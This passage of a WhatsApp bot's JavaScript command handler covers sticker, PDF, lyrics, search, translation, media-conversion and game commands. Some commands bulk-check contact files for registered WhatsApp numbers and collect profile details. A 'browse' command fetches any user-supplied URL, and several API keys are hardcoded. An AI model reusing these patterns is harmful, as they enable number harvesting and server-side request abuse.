        await conn.sendVideoAsSticker(m.chat, media, m, {
          packname: pcknms ? pcknms : global.packname,
          author: atnms ? atnms : global.author,
        });
      }
    
      else {
        return reply(`Send or reply to images, videos, or gifs with captions ${prefix + command}`);
      }
    } catch (error) {
      console.error('Error processing sticker:', error);
      reply('An error occurred while processing the sticker.');
    }
}
break
case "topdf":
case "pdf": {
try {
        if (!q) return reply("Please provide the text you want to convert to PDF. *Eg* `.topdf` *Kevin Ug🇺🇬*");

        // Create a new PDF document
        const doc = new PDFDocument();
        let buffers = [];
        doc.on('data', buffers.push.bind(buffers));
        doc.on('end', async () => {
            const pdfData = Buffer.concat(buffers);

            // Send the PDF file
            await conn.sendMessage(from, {
                document: pdfData,
                mimetype: 'application/pdf',
                fileName: 'Jexploit .pdf',
                caption: `${global.wm}`
            }, { quoted: mek });
        });

        // Add text to the PDF
        doc.text(q);

        // Finalize the PDF and end the stream
        doc.end();

    } catch (e) {
        console.error(e);
        reply(`Error: ${e.message}`);
    }
} 
break
case "fliptext": {
    if (args.length < 1) return reply(`*Example:\n${prefix}fliptext Kelvin*`);
    
    let quere = args.join(" ");
    let flipe = quere.split("").reverse().join("");
    
    reply(`Normal:\n${quere}\nFlip:\n${flipe}`);
}
break
case 'take':
case 'steal': {
    await takeCommand(conn, m.chat, m, args);    
}
break
case "qrcode": {
if (!text) return reply("Enter text or URL");

    try {
      let res = await fetch(`https://api.qrserver.com/v1/create-qr-code/?data=${text}&size=200x200`);
      let qrCodeUrl = res.url;

      await conn.sendMessage(m.chat, { image: { url: qrCodeUrl } }, { quoted: m });
    } catch (error) {
      console.error('Error generating QR code:', error);
      reply('An error occurred while generating the QR code.');
    }
}
break
case "getdevice": {
   if (!m.quoted) {
      return reply('*Please quote a message to use this command!*');
    }
    
    console.log('Quoted Message:', m.quoted);
console.log('Quoted Key:', m.quoted?.key);

    try {
      const quotedMsg = await m.getQuotedMessage();

      if (!quotedMsg) {
        return reply('*Could not detect, please try with newly sent message!*');
      }

      const messageId = quotedMsg.key.id;

      const device = getDevice(messageId) || 'Unknown';

      reply(`The message is sent from *${device}* device.`);
    } catch (err) {
      console.error('Error determining device:', err);
      reply('Error determining device: ' + err.message);
    }
}
break
case "mediainfo": {
    if (!m.quoted) return reply(mess.noquoted);

    try {
        const quoted = m.quoted;
        const buffer = await quoted.download();
        if (!buffer || !buffer.length) return reply(mess.nomedia);

        const mimetype = quoted.mimetype || 'unknown';
        const sizeStr = formatSize(buffer.length);
        const category = mimetype.startsWith('image/') ? '🖼️ Image'
            : mimetype.startsWith('video/') ? '🎬 Video'
            : mimetype.startsWith('audio/') ? '🎵 Audio'
            : mimetype.includes('webp') ? '🩹 Sticker'
            : '📄 Document';

        let extra = '';
        if (mimetype.startsWith('image/')) {
            try {
                const img = await jimp.read(buffer);
                extra = `\n📐 *Dimensions:* ${img.bitmap.width} x ${img.bitmap.height}px`;
            } catch (dimErr) {
                // Not a jimp-readable format (e.g. some webp stickers) - just skip dimensions.
            }
        }

        const fileName = quoted.fileName || quoted.filename || null;

        const info = `🔍 *Media Info*\n\n`
            + `${category}\n`
            + `📦 *MIME type:* ${mimetype}\n`
            + `💾 *Size:* ${sizeStr}${extra}`
            + (fileName ? `\n📎 *Filename:* ${fileName}` : '');

        reply(info);
    } catch (error) {
        console.error('Mediainfo command error:', error);
        reply(mess.error);
    }
}
break
case "backup": {
    if (!Access) return reply(mess.owner);

    try {
        await reply(mess.wait);

        const zip = new AdmZip();
        const candidates = [
            path.join(__dirname, '..', 'data', 'database.json'),
            path.join(__dirname, '..', 'data', 'owner.json'),
            path.join(__dirname, '..', 'data', 'bot.db'),
            path.join(__dirname, 'lib', 'database', 'store.json'),
            path.join(__dirname, 'lib', 'database', 'badwords.json'),
        ];

        let added = 0;
        for (const filePath of candidates) {
            if (fs.existsSync(filePath)) {
                zip.addLocalFile(filePath);
                added++;
            }
        }

        if (!added) {
            return reply(global.mess.make.error('No backup-able data files were found.'));
        }

        const zipBuffer = zip.toBuffer();
        const timestamp = moment(Date.now()).tz(`${timezones}`).format('YYYY-MM-DD_HH-mm');

        await conn.sendMessage(m.chat, {
            document: zipBuffer,
            mimetype: 'application/zip',
            fileName: `${global.botname}-backup-${timestamp}.zip`,
            caption: global.mess.make.success(`Backed up ${added} file(s).`)
        }, { quoted: m });

    } catch (error) {
        console.error('Backup command error:', error);
        reply(mess.error);
    }
}
break
case "browse": {
if (!text) return reply("Enter URL");

    try {
      let res = await fetch(text);

      if (res.headers.get('Content-Type').includes('application/json')) {
        let json = await res.json();
        await conn.sendMessage(m.chat, { text: JSON.stringify(json, null, 2) }, { quoted: m });
      } else {
        let resText = await res.text();
        await conn.sendMessage(m.chat, { text: resText }, { quoted: m });
      }

      if (!res.ok) throw new Error(`HTTP Error ${res.status}`);
    } catch (error) {
      reply(`Error fetching URL: ${error.message}`);
    }
}
break
case "filtervcf": {
const quoted = m.quoted ? m.quoted : null;
    const mime = quoted?.mimetype || "";
    const normalizePhoneNumber = (phone) => {
      if (!phone || typeof phone !== 'string') return null;
      return phone.replace(/\D/g, '');
    };

    if (!quoted || !(mime === "text/vcard" || mime === "text/x-vcard")) {
      return conn.sendMessage(m.chat, { 
        text: "❌ *Error:* Reply to a `.vcf` file with `.filtervcf` or `.cleanvcf`!" 
      }, { quoted: m });
    }

    try {
      const media = await quoted.download();
      const vcfContent = media.toString('utf8');
      
      await conn.sendMessage(m.chat, { 
        text: "🔍 Filtering VCF - checking WhatsApp numbers, this may take a while..." 
      }, { quoted: m });

      const vCards = vcfContent.split('END:VCARD')
        .map(card => card.trim())
        .filter(card => card.length > 0);

      const validContacts = [];
      const invalidContacts = [];
      let processed = 0;

      for (const card of vCards) {
        try {
          const telMatch = card.match(/TEL[^:]*:([^\n]+)/);
          if (!telMatch) continue;
          
          const phoneRaw = telMatch[1].trim();
          const phoneNumber = normalizePhoneNumber(phoneRaw);
          if (!phoneNumber) continue;

          const jid = `${phoneNumber}@s.whatsapp.net`;
          const result = await conn.onWhatsApp(jid);
          
          if (result.length > 0 && result[0].exists) {
            validContacts.push(card);
          } else {
            invalidContacts.push(phoneNumber);
          }
        } catch (error) {
          console.error('Error processing contact:', error);
        }
      }

      const filteredVcf = validContacts.join('\nEND:VCARD\n') + (validContacts.length > 0 ? '\nEND:VCARD' : '');
      
      const resultMessage = `✅ *VCF Filtering Complete*\n\n` +
        `• Total contacts: ${vCards.length}\n` +
        `• Valid WhatsApp contacts: ${validContacts.length}\n` +
        `• Non-WhatsApp numbers removed: ${invalidContacts.length}\n\n` +
        `Sending filtered VCF file...`;

      await conn.sendMessage(m.chat, { text: resultMessage }, { quoted: m });

      await conn.sendMessage(m.chat, { 
        document: Buffer.from(filteredVcf), 
        mimetype: "text/x-vcard", 
        fileName: "filtered_contacts.vcf" 
      });

    } catch (error) {
      await conn.sendMessage(from, { 
        text: `❌ *Error:* ${error.message}` 
      }, { quoted: m });
    }
}
break
case 'removebg': {
    const quoted = m.quoted ? m.quoted : null;
    const mime = quoted?.mimetype || "";
    
    if (!quoted || !/image/.test(mime)) {
        return reply("Please reply to an image to remove its background.");
    }
    
    try {
        await conn.sendPresenceUpdate('composing', from);
        
        // Upload image and get URL
        const mediaUrl = await handleMediaUpload(quoted, conn, mime);
        
        if (!mediaUrl) {
            return reply("Failed to upload image. Please try again.");
        }
        
        const apiUrl = `https://api.princetechn.com/api/tools/removebg?apikey=prince&url=${encodeURIComponent(mediaUrl)}`;
        const { data } = await axios.get(apiUrl, { timeout: 30000 });
        
        if (data && data.success && data.result) {
            await conn.sendMessage(from, { image: { url: data.result }, caption: "Background removed successfully!" }, { quoted: m });
        } else {
            reply("Failed to remove background. Please try again with a different image.");
        }
    } catch (error) {
        console.error('RemoveBG error:', error.message);
        reply("Error removing background. Please try again later!");
    }
    
}
break
case "styletext": {
if (!text) return reply('*Enter a text!*');
    
    try {
      let anu = await styletext(text);
      let teks = `Styles for ${text}\n\n`;
      
      for (let i of anu) {
        teks += `□ *${i.name}* : ${i.result}\n\n`;
      }
      
      reply(teks);
    } catch (error) {
      console.error(error);
      reply('*An error occurred while fetching fancy text styles.*');
    }
}
break
case "tourl":
case "url": {
    const quoted = m.quoted || m.msg?.quoted;
    const mime = quoted?.mimetype || quoted?.msg?.mimetype;

    if (!quoted || !mime) {
        return reply('*Please reply to a media message!*');
    }

    try {
        await conn.sendMessage(m.chat, { react: { text: "⏳", key: m.key } });
        
        const mediaUrl = await handleMediaUpload(quoted, conn, mime);
        
        if (!mediaUrl || mediaUrl.includes('exceeds the limit')) {
            return reply(`❌ ${mediaUrl || 'Upload failed!'}`);
        }

        const { sendButtons } = require('gifted-btns');

        await sendButtons(conn, m.chat, {
            title: '📎 MEDIA UPLOADED',
            text: `✅ *Uploaded successfully!*\n\n🔗 *Link:* ${mediaUrl}`,
            footer: 'Tap a button below',
            buttons: [
                {
                    name: 'cta_copy',
                    buttonParamsJson: JSON.stringify({
                        display_text: '📋 Copy Link',
                        copy_code: mediaUrl
                    })
                },
                {
                    name: 'cta_url',
                    buttonParamsJson: JSON.stringify({
                        display_text: '🌐 Open Link',
                        url: mediaUrl
                    })
                }
            ]
        }, { quoted: m });

        await conn.sendMessage(m.chat, { react: { text: "✅", key: m.key } });

    } catch (error) {
        console.error('Upload error:', error);
        await conn.sendMessage(m.chat, { react: { text: "❌", key: m.key } });
        reply('*❌ An error occurred while uploading the media.*');
    }
    
}
break
case "npm": {
try {
    // Check if a package name is provided
    if (!args.length) {
      return reply("Please provide the name of the npm package you want to search for. Example: .npm express");
    }

    const packageName = args.join(" ");
    const apiUrl = `https://registry.npmjs.org/${encodeURIComponent(packageName)}`;

    // Fetch package details from npm registry
    const response = await axios.get(apiUrl);
    if (response.status !== 200) {
      throw new Error("Package not found or an error occurred.");
    }

    const packageData = response.data;
    const latestVersion = packageData["dist-tags"].latest;
    const description = packageData.description || "No description available.";
    const npmUrl = `https://www.npmjs.com/package/${packageName}`;
    const license = packageData.license || "Unknown";
    const repository = packageData.repository ? packageData.repository.url : "Not available";

    // Create the response message
    const message = `
*${global.botname} npm search*

*👀 NPM PACKAGE:* ${packageName}
*📄 DESCRIPTION:* ${description}
*⏸️ LAST VERSION:* ${latestVersion}
*🪪 LICENSE:* ${license}
*🪩 REPOSITORY:* ${repository}
*🔗 NPM URL:* ${npmUrl}
`;

    // Send the message
    await conn.sendMessage(from, { text: message }, { quoted: mek });

  } catch (error) {
    console.error("Error:", error);
    reply("An error occurred: " + error.message);
  }
}
break
case "userinfo":
case "ui": {
    try {
        // 1. DETERMINE TARGET USER
        let userJid = quoted?.sender || 
                     mek.message?.extendedTextMessage?.contextInfo?.mentionedJid?.[0] || 
                     sender;

        // 2. VERIFY USER EXISTS
        const [user] = await conn.onWhatsApp(userJid).catch(() => []);
        if (!user?.exists) return reply("❌ User not found on WhatsApp");

        // 3. GET PROFILE PICTURE
        let ppUrl;
        try {
            ppUrl = await conn.profilePictureUrl(userJid, 'image');
        } catch {
            ppUrl = 'https://i.ibb.co/KhYC4FY/1221bc0bdd2354b42b293317ff2adbcf-icon.png';
        }

        // 4. GET NAME (MULTI-SOURCE FALLBACK)
        let userName = userJid.split('@')[0];
        try {
            // Try group participant info first
            if (isGroup) {
                const member = participants.find(p => p.id === userJid);
                if (member?.notify) userName = member.notify;
            }
            
            // Try contact DB
            if (userName === userJid.split('@')[0] && conn.contactDB) {
                const contact = await conn.contactDB.get(userJid).catch(() => null);
                if (contact?.name) userName = contact.name;
            }
            
            // Try presence as final fallback
            if (userName === userJid.split('@')[0]) {
                const presence = await conn.presenceSubscribe(userJid).catch(() => null);
                if (presence?.pushname) userName = presence.pushname;
            }
        } catch (e) {
            console.log("Name fetch error:", e);
        }

        // 5. GET BIO/ABOUT
        let bio = {};
        try {
            // Try personal status
            const statusData = await conn.fetchStatus(userJid).catch(() => null);
            if (statusData?.status) {
                bio = {
                    text: statusData.status,
                    type: "Personal",
                    updated: statusData.setAt ? new Date(statusData.setAt * 1000) : null
                };
            } else {
                // Try business profile
                const businessProfile = await conn.getBusinessProfile(userJid).catch(() => null);
                if (businessProfile?.description) {
                    bio = {
                        text: businessProfile.description,
                        type: "Business",
                        updated: null
                    };
                }
            }
        } catch (e) {
            console.log("Bio fetch error:", e);
        }

        // 6. GET GROUP ROLE
        let groupRole = "";
        if (isGroup) {
            const participant = participants.find(p => p.id === userJid);
            groupRole = participant?.admin ? "👑 Admin" : "👥 Member";
        }

        // 7. FORMAT OUTPUT
        const formattedBio = bio.text ? 
            `${bio.text}\n└─ 📌 ${bio.type} Bio${bio.updated ? ` | 🕒 ${bio.updated.toLocaleString()}` : ''}` : 
            "No bio available";

        const userInfo = `
*GC MEMBER INFORMATION 🧊*

📛 *Name:* ${userName}
🔢 *Number:* ${userJid.replace(/@.+/, '')}
📌 *Account Type:* ${user.isBusiness ? "💼 Business" : user.isEnterprise ? "🏢 Enterprise" : "👤 Personal"}

*📝 About:*
${formattedBio}

*⚙️ Account Info:*
✅ Registered: ${user.isUser ? "Yes" : "No"}
🛡️ Verified: ${user.verifiedName ? "✅ Verified" : "❌ Not verified"}
${isGroup ? `👥 *Group Role:* ${groupRole}` : ''}
`.trim();

        // 8. SEND RESULT
        await conn.sendMessage(from, {
            image: { url: ppUrl },
            caption: userInfo,
            mentions: [userJid]
        }, { quoted: mek });

    } catch (e) {
        console.error("Person command error:", e);
        reply(`❌ Error: ${e.message || "Failed to fetch profile"}`);
    }
}
break
case "trt": 
case "translate": {
if (!text) {
            return reply(`🌍 *Translate to English*\n\nUsage: ${prefix}translate <text>\n\nExamples:\n• ${prefix}translate Hola\n• ${prefix}translate Bonjour\n• ${prefix}translate 你好`);
        }

        try {
            // React immediately
            await conn.sendMessage(m.chat, {
                react: { text: "🌍", key: m.key }
            });

            const apiUrl = `https://api.popcat.xyz/v2/translate?to=en&text=${encodeURIComponent(text)}`;
            const res = await fetch(apiUrl, { timeout: 10000 });
            const data = await res.json();

            // Check for errors
            if (data.error === true) {
                return reply(`❌ Translation failed: ${data.message || 'Unknown error'}`);
            }

            
            let translated = data.message?.translated;
            
            // If translated is still an object, try to extract string
            if (translated && typeof translated === 'object') {
                translated = translated.text || translated.translated || JSON.stringify(translated);
            }
            
            // Validate we have a string
            if (!translated || typeof translated !== 'string') {
                return reply(`❌ Translation failed. Could not extract translation from response.`);
            }

            // Clean and format
            await conn.sendMessage(m.chat, {
                text: `*TRANSLATION*\n\n🗣️ *Original:* ${text}\n\n*Translatd:* ${translated}\n\n`
            }, { quoted: m });

        } catch (error) {
            console.error('Translate error:', error);
            
            if (error.message.includes('timeout')) {
                reply('⏰ Translation timeout. Try shorter text.');
            } else {
                reply('❌ Translation failed. Try again.');
            }
        }
}
break
case "tovideo": {
 if (!m.quoted) return reply(`Reply to a sticker with caption *${prefix + command}*`);
    if (!m.quoted.mimetype.includes('webp')) return reply(`Please reply to a webp sticker`);
    
    try {
      const media = await m.quoted.download();
      const videoUrl = await webp2mp4(media);
      
      if (!videoUrl) throw new Error('Conversion failed');
      
      await conn.sendFile(m.chat, videoUrl, 'converted.mp4', '', m);
      
    } catch (error) {
      console.error(error);
      reply('❌ Failed to convert sticker to video. Please try again later.');
    }
}
break
case "videonote":
case "tovideonote":
case "ptv":
case "tovn": {
const MAX_DURATION = 60;
        const SIZE = 480;
        const ts = Date.now();
        const inputFile = path.join(getTempDir(), `ptv_in_${ts}.tmp`);
        const outputFile = path.join(getTempDir(), `ptv_out_${ts}.mp4`);

        try {
            await conn.sendMessage(m.chat, { react: { text: '🎥', key: m.key } });

            // Better detection for quoted video
            let sourceMsg = null;
            
            if (m.quoted) {
                if (m.quoted.mtype === 'videoMessage') {
                    sourceMsg = m.quoted;
                }
                else if (m.quoted.msg?.videoMessage) {
                    sourceMsg = m.quoted;
                }
                else if (m.quoted.mtype === 'documentMessage' && m.quoted.mimetype?.includes('video')) {
                    sourceMsg = m.quoted;
                }
            }
            
            if (!sourceMsg && m.mtype === 'videoMessage') {
                sourceMsg = m;
            }

            if (!sourceMsg) {
                await conn.sendMessage(m.chat, { react: { text: '❌', key: m.key } });
                return reply(`❌ Reply to a *video* (or gif) with *${prefix + command}* to convert it to a video note.`);
            }

            const buf = await sourceMsg.download();
            if (!buf || buf.length === 0) throw new Error('Failed to download the video.');

            fs.writeFileSync(inputFile, buf);

            // Convert using fluent-ffmpeg
            await convertToVideoNote(inputFile, outputFile, MAX_DURATION, SIZE);

            if (!fs.existsSync(outputFile) || fs.statSync(outputFile).size === 0) {
                throw new Error('Conversion produced an empty file.');
            }

            const outBuf = fs.readFileSync(outputFile);

            // Send as WhatsApp PTV (video note)
            await conn.sendMessage(m.chat, {
                video: outBuf,
                ptv: true,
                mimetype: 'video/mp4',
            }, { quoted: m });

            await conn.sendMessage(m.chat, { react: { text: '✅', key: m.key } });

        } catch (error) {
            console.error('[PTV] Error:', error);
            await conn.sendMessage(m.chat, { react: { text: '❌', key: m.key } });
            reply(`🚫 PTV error: ${error.message}`);
        } finally {
            [inputFile, outputFile].forEach(f => {
                try { if (fs.existsSync(f)) fs.unlinkSync(f); } catch (_) {}
            });
        }
}
break
case "toimage": {
const quoted = m.quoted || m.msg?.quoted;
    const mime = quoted?.mimetype || quoted?.msg?.mimetype;
    if (!quoted || !/webp/.test(mime)) {
      return reply(`*Send or reply to a sticker with the caption ${prefix + command}*`);
    }

    try {
      const media = await quoted.download();
      const inputPath = path.join(__dirname, getRandom('.webp'));
      fs.writeFileSync(inputPath, media);
      const outputPath = path.join(__dirname, getRandom('.png'));
      exec(`ffmpeg -i ${inputPath} ${outputPath}`, (err) => {
        fs.unlinkSync(inputPath); 

        if (err) {
          console.error('Error converting to image:', err);
          return reply('An error occurred while converting the sticker to an image.');
        }
        const buffer = fs.readFileSync(outputPath);
        conn.sendMessage(m.chat, { image: buffer }, { quoted: m });    
        fs.unlinkSync(outputPath);
      });
    } catch (error) {
      console.error('Error converting to image:', error);
      reply('An error occurred while converting the sticker to an image.');
    }
}
break
case 'lyrics': {
      if (!text) {
            return reply(`🎵 *Lyrics Finder*\n\nUsage: ${prefix}lyrics <song name>\n\nExamples:\n• ${prefix}lyrics shape of you\n• ${prefix}lyrics Sekkle down by bunnie Gunter\n• ${prefix}lyrics Blinding Lights The Weeknd`);
        }

        try {
            await reply(`🔍 Searching lyrics for: *"${text}"*...`);

            let lyricsData;
            let success = false;

            // Try primary API first (popcat)
            try {
                const apiUrl = `https://api.popcat.xyz/v2/lyrics?song=${encodeURIComponent(text)}`;
                const res = await fetch(apiUrl, { timeout: 15000 });
                
                if (!res.ok) throw new Error(`API status: ${res.status}`);
                
                const data = await res.json();

                if (data.error !== true && data.message && typeof data.message === 'object' && data.message.lyrics) {
                    lyricsData = data.message;
                    success = true;
                } else {
                    throw new Error('Primary API returned no lyrics');
                }
            } catch (primaryError) {
                console.log('Primary API failed, trying fallback API...');
                
                // Fallback to new API
                const fallbackUrl = `https://api.nexray.eu.cc/search/lyrics?q=${encodeURIComponent(text)}`;
                const fallbackRes = await fetch(fallbackUrl);
                const fallbackData = await fallbackRes.json();
                
                if (fallbackData.status && fallbackData.result && fallbackData.result.lyrics) {
                    lyricsData = {
                        title: fallbackData.result.title,
                        artist: fallbackData.result.artist,
                        lyrics: fallbackData.result.lyrics.plain_lyrics || fallbackData.result.lyrics.synced_lyrics,
                        image: fallbackData.result.thumbnail
                    };
                    success = true;
                } else {
                    throw new Error('Fallback API also failed');
                }
            }

            if (!success || !lyricsData) {
                return reply(`No lyrics found for *"${text}"*\n\nTry:\n• Add artist name\n• Check spelling\n• Use exact title`);
            }

            const lyrics = lyricsData.lyrics;
            const artist = lyricsData.artist || 'Unknown';
            const title = lyricsData.title || text;
            const image = lyricsData.image;

            // Clean up lyrics (remove "Contributor" line if present)
            const cleanLyrics = lyrics.replace(/^\d+\s+Contributor.*?\n/i, '');

            // Format message (max 4000 chars for WhatsApp)
            let message = `🎵 *${title}*\n🎤 *Artist:* ${artist}\n\n📖 *Lyrics:*\n\n${cleanLyrics}`;
            
            if (message.length > 3500) {
                message = message.substring(0, 3500) + '\n\n*Lyrics truncated - song too long*';
            }
            
            message += `\n\n${global.wm || ''}`;

            // Send image first if available
            if (image && typeof image === 'string' && image.includes('http') && !image.includes('default_cover_image')) {
                try {
                    await conn.sendMessage(m.chat, {
                        image: { url: image },
                        caption: `🎵 *${title}*\n🎤 *Artist:* ${artist}`
                    }, { quoted: m });
                    
                    // Small delay
                    await new Promise(resolve => setTimeout(resolve, 300));
                } catch (e) {
                    console.log('Image failed:', e.message);
                }
            }

            // Send lyrics
            await conn.sendMessage(m.chat, { text: message }, { quoted: m });

        } catch (error) {
            console.error('Lyrics error:', error);
            
            let errMsg = `Error: ${error.message}`;
            if (error.message.includes('timeout')) errMsg = 'Request timed out';
            if (error.message.includes('network')) errMsg = 'Network error';
            if (error.message.includes('status: 5')) errMsg = 'Service unavailable';
            
            reply(`${errMsg}\n\nTry again in a few moments!`);
        }
}
break
case 'playstore': { 
const query = args.join(" ");   
    if (!query) {
        return reply("*Please provide an app name to search. Example: !playstore whatsapp*");
    }
    
    try {
        const apiUrl = `https://api.princetechn.com/api/search/playstore?apikey=${global.princetechn || 'prince'}&query=${encodeURIComponent(query)}`;
        const { data } = await axios.get(apiUrl, { timeout: 10000 });
        
        if (data && data.success && data.results && data.results.length > 0) {
            const app = data.results[0];
            const resultText = `Name: ${app.name}\nDeveloper: ${app.developer}\nApp ID: ${app.appId}\nRating: ${app.rating}\nSummary: ${app.summary}\nLink: ${app.link}\nDeveloper Link: ${app.link_dev}`;
            reply(resultText);
        } else {
            reply(`No apps found for "${query}".`);
        }
    } catch (error) {
        console.error('Playstore error:', error.message);
        reply("Error searching Play Store. Please try again later!");
    }
    
}
break
case "yts": 
case "ytsearch": {
    if (!text) return reply(`📌 *Example: ${prefix + command} Eminem Godzilla*`);

      try {
        const searchResults = await yts(text);
        if (!searchResults.all.length) return reply("❌ *No YouTube results found.*");

        let responseText = `🎥 *YouTube Search Results for:* ${text}\n\n`;
        searchResults.all.slice(0, 10).forEach((video, index) => {
          responseText += `□ *${index + 1}.* ${video.title}\n□ *Uploaded:* ${video.ago}\n□ *Views:* ${video.views}\n□ *Duration:* ${video.timestamp}\n□ *URL:* ${video.url}\n\n─────────────────\n\n`;
        });

        await conn.sendMessage(
          m.chat,
          { image: { url: searchResults.all[0].thumbnail }, caption: responseText },
          { quoted: m }
        );
      } catch (error) {
        console.error("YT Search command failed:", error);
        reply("❌ *An error occurred while fetching YouTube search results.*");
      }
}
break
case "yts2": {
    const query = args.join(' ');
    
    if (!query) return reply("*Please provide a search term. Example: `.yts2 JEXPLOIT-BOT*`");
    
    try {
      const response = await fetch(`${global.siputzx}/api/s/youtube?query=${encodeURIComponent(query)}`);
      const data = await response.json();
      
      if (!data.status || !data.data || data.data.length === 0) {
        return reply(`❌ No videos found for "${query}"`);
      }
      
      const videos = data.data.slice(0, 5); // Show first 5 results
      
      let message = `📺 *YouTube Search Results for "${query}"*\n\n`;
      
      videos.forEach((video, index) => {
        message += `*${index + 1}. ${video.title}*\n`;
        message += `   👤 Channel: ${video.author?.name || 'Unknown'}\n`;
        message += `   ⏱️ Duration: ${video.timestamp || 'N/A'}\n`;
        message += `   👁️ Views: ${video.views?.toLocaleString() || 'N/A'}\n`;
        message += `   📅 Uploaded: ${video.ago || 'N/A'}\n`;
        message += `   🔗 Link: ${video.url}\n\n`;
      });
      
      message += `> ${global.wm || ''}`;
      
      reply(message);
      
    } catch (error) {
      console.error('YouTube search error:', error);
      reply("❌ Error searching YouTube. Try again later.");
    }
}
break
case 'ytplay':
case 'ytaudio': {
    await ytplayCommand(conn, m.chat, text, m);
   
}
break
case "imdb":
case "movie": {
if (!text) return reply("Provide a movie or series name.");
      
      try {
        const { data } = await axios.get(`http://www.omdbapi.com/?apikey=742b2d09&t=${text}&plot=full`);
        if (data.Response === "False") throw new Error();

        const imdbText = `🎬 *IMDB SEARCH*\n\n`
          + `*Title:* ${data.Title}\n*Year:* ${data.Year}\n*Rated:* ${data.Rated}\n`
          + `*Released:* ${data.Released}\n*Runtime:* ${data.Runtime}\n*Genre:* ${data.Genre}\n`
          + `*Director:* ${data.Director}\n*Actors:* ${data.Actors}\n*Plot:* ${data.Plot}\n`
          + `*IMDB Rating:* ${data.imdbRating} ⭐\n*Votes:* ${data.imdbVotes}`;

        conn.sendMessage(m.chat, { image: { url: data.Poster }, caption: imdbText }, { quoted: m });
      } catch (error) {
        reply("❌ Unable to fetch IMDb data.");
      }
}
break
case 'define': {
    const term = args.join(' ');
    
    if (!term) {
        return reply("*Please provide a word to define. Example: !define dog*");
    }
    
    try {
        const apiUrl = `https://api.princetechn.com/api/tools/define?apikey=${global.princetechn || 'prince'}&term=${encodeURIComponent(term)}`;
        const { data } = await axios.get(apiUrl, { timeout: 10000 });
        
        if (data && data.success && data.results && data.results.length > 0) {
            const firstResult = data.results[0];
            const resultText = `Word: ${firstResult.word}\n\nDefinition: ${firstResult.definition}\n\nExample: ${firstResult.example}`;
            reply(resultText);
        } else {
            reply(`No definition found for "${term}".`);
        }
    } catch (error) {
        console.error('Define error:', error.message);
        reply("Error fetching definition. Please try again later!");
    }
    
}
break
case "shazam": {
 const quoted = m.quoted ? m.quoted : null || m.msg ;
 const mime = quoted?.mimetype || ""; 
      if (!quoted || !/audio|video/.test(mime)) return reply("Reply to an audio or video to identify music.");
      
try {
    const media = await m.quoted.download();
    const filePath = `./tmp/${m.sender}.${mime.split('/')[1]}`;
    fs.writeFileSync(filePath, media);
    const res = await acr.identify(fs.readFileSync(filePath));
    if (res.status.code != 0) throw new Error(res.status.msg);

    //  this check before accessing music[0]
    if (!res.metadata?.music || res.metadata.music.length === 0) {
        return reply("No music identified in this audio/video.");
    }

    const { title, artists, album, release_date } = res.metadata.music[0];
    const resultText = `  *Music Identified!*\n\n*Title:* ${title}\n*Artist(s):* ${artists.map(v => v.name).join(', ')}\n*Album:* ${album?.name || 'Unknown'}\n*Release Date:* ${release_date || 'Unknown'}`;
    
    reply(resultText);
} catch (error) {
    console.error(error);
    reply("Error identifying music: " + error.message);
      }
}
break
case "instagramuser":
case "iguser": {
const username = args[0];
        
        if (!username) return reply("*Please provide an Instagram username. Example: `.iguser siputzx_*`");
        
        try {
            await reply(`🔍 Searching for @${username}...`);
            
            const response = await fetch(`${global.mess.siputzx}/api/d/igram?url=${encodeURIComponent(username)}`);
            const data = await response.json();
            
            if (!data.status || !data.data?.result?.length) {
                return reply(`❌ User "@${username}" not found.`);
            }
            
            const user = data.data.result[0].user;
            
            let message = `*📸 INSTAGRAM PROFILE*\n\n`;
            message += `👤 *Username:* @${user.username}\n`;
            message += `📛 *Name:* ${user.full_name || 'Not set'}\n`;
            message += `📝 *Bio:* ${user.biography || 'No bio'}\n`;
            message += `🔗 *Website:* ${user.external_url || 'None'}\n\n`;
            message += `👥 *Followers:* ${user.follower_count?.toLocaleString() || 0}\n`;
            message += `👣 *Following:* ${user.following_count?.toLocaleString() || 0}\n`;
            message += `📹 *Posts:* ${user.media_count?.toLocaleString() || 0}\n`;
            message += `🔒 *Private:* ${user.is_private ? 'Yes' : 'No'}\n`;
            message += `✅ *Verified:* ${user.is_verified ? 'Yes' : 'No'}\n\n`;
            
            if (user.profile_pic_url) {
                await conn.sendMessage(m.chat, {
                    image: { url: user.profile_pic_url },
                    caption: message
                }, { quoted: m });
            } else {
                reply(message);
            }
            
            await conn.sendMessage(m.chat, { react: { text: "✅", key: m.key } });
            
        } catch (error) {
            console.error('Instagram user error:', error);
            reply("❌ Error fetching Instagram profile. Try again later.");
            await conn.sendMessage(m.chat, { react: { text: "❌", key: m.key } });
        }
}
break
case 'chord':
case 'cr': {
  if(!text) return m.reply(`*query input*`);
  let anu = `https://api.diioffc.web.id/api/search/chord?query=${encodeURIComponent(text)}`;
  const res = await fetch(anu)
  const response = await res.json();
  m.reply(`Url: ${response.result.url}\nArtis: ${response.result.artist}\nArtisUrl: ${response.result.artistUrl}\nJudul: ${response.result.title}\nChord: ${response.result.chord}`), { quoted: m };
}
break
case "dares":
case "dare": {

    await dareCommand(conn, from, m);
    
}
break
case "truth": {

    await truthCommand(conn, from, m);
    
}
break
case "truthdetecter": {
   if (!m.quoted) return reply(`Please reply to the message you want to detect!`);

    let responses = [
      "That's a blatant lie!",
      "Truth revealed!",
      "Lie alert!",
      "Hard to believe, but true!",
      "Professional liar detected!",
      "Fact-check: TRUE",
      "Busted! That's a lie!",
      "Unbelievable, but FALSE!",
      "Detecting... TRUTH!",
      "Lie detector activated: FALSE!",
      "Surprisingly, TRUE!",
      "My instincts say... LIE!",
      "That's partially true!",
      "Can't verify, try again!",
      "Most likely, TRUE!",
      "Don't believe you!",
      "Surprisingly, FALSE!",
      "Truth!",
      "Honest as a saint!",
      "Deceptive much?",
      "Absolutely true!",
      "Completely false!",
      "Seems truthful.",
      "Not buying it!",
      "You're lying through your teeth!",
      "Hard to believe, but it's true!",
      "I sense honesty.",
      "Falsehood detected!",
      "Totally legit!",
      "Lies, lies, lies!",
      "You can't fool me!",
      "Screams truth!",
      "Fabrication alert!",
      "Spot on!",
      "Fishy story, isn't it?",
      "Unquestionably true!",
      "Pure fiction!"
    ];

    let result = responses[Math.floor(Math.random() * responses.length)];
    let replyText = `*RESULT*: ${result}`;

    await reply(replyText);
}
break
case "fact": {
    try {
      const { data } = await axios.get(`https://nekos.life/api/v2/fact`);
      return reply(`*FACT:* ${data.fact}\n`);
    } catch (err) {
      console.error(err);
      return reply('*An error occurred while fetching the fact.*');
    }
}
break
case "truth": {
const truths = [
      "What's your biggest fear?",
      "Have you ever lied to your best friend?",
      "What's your deepest secret?",
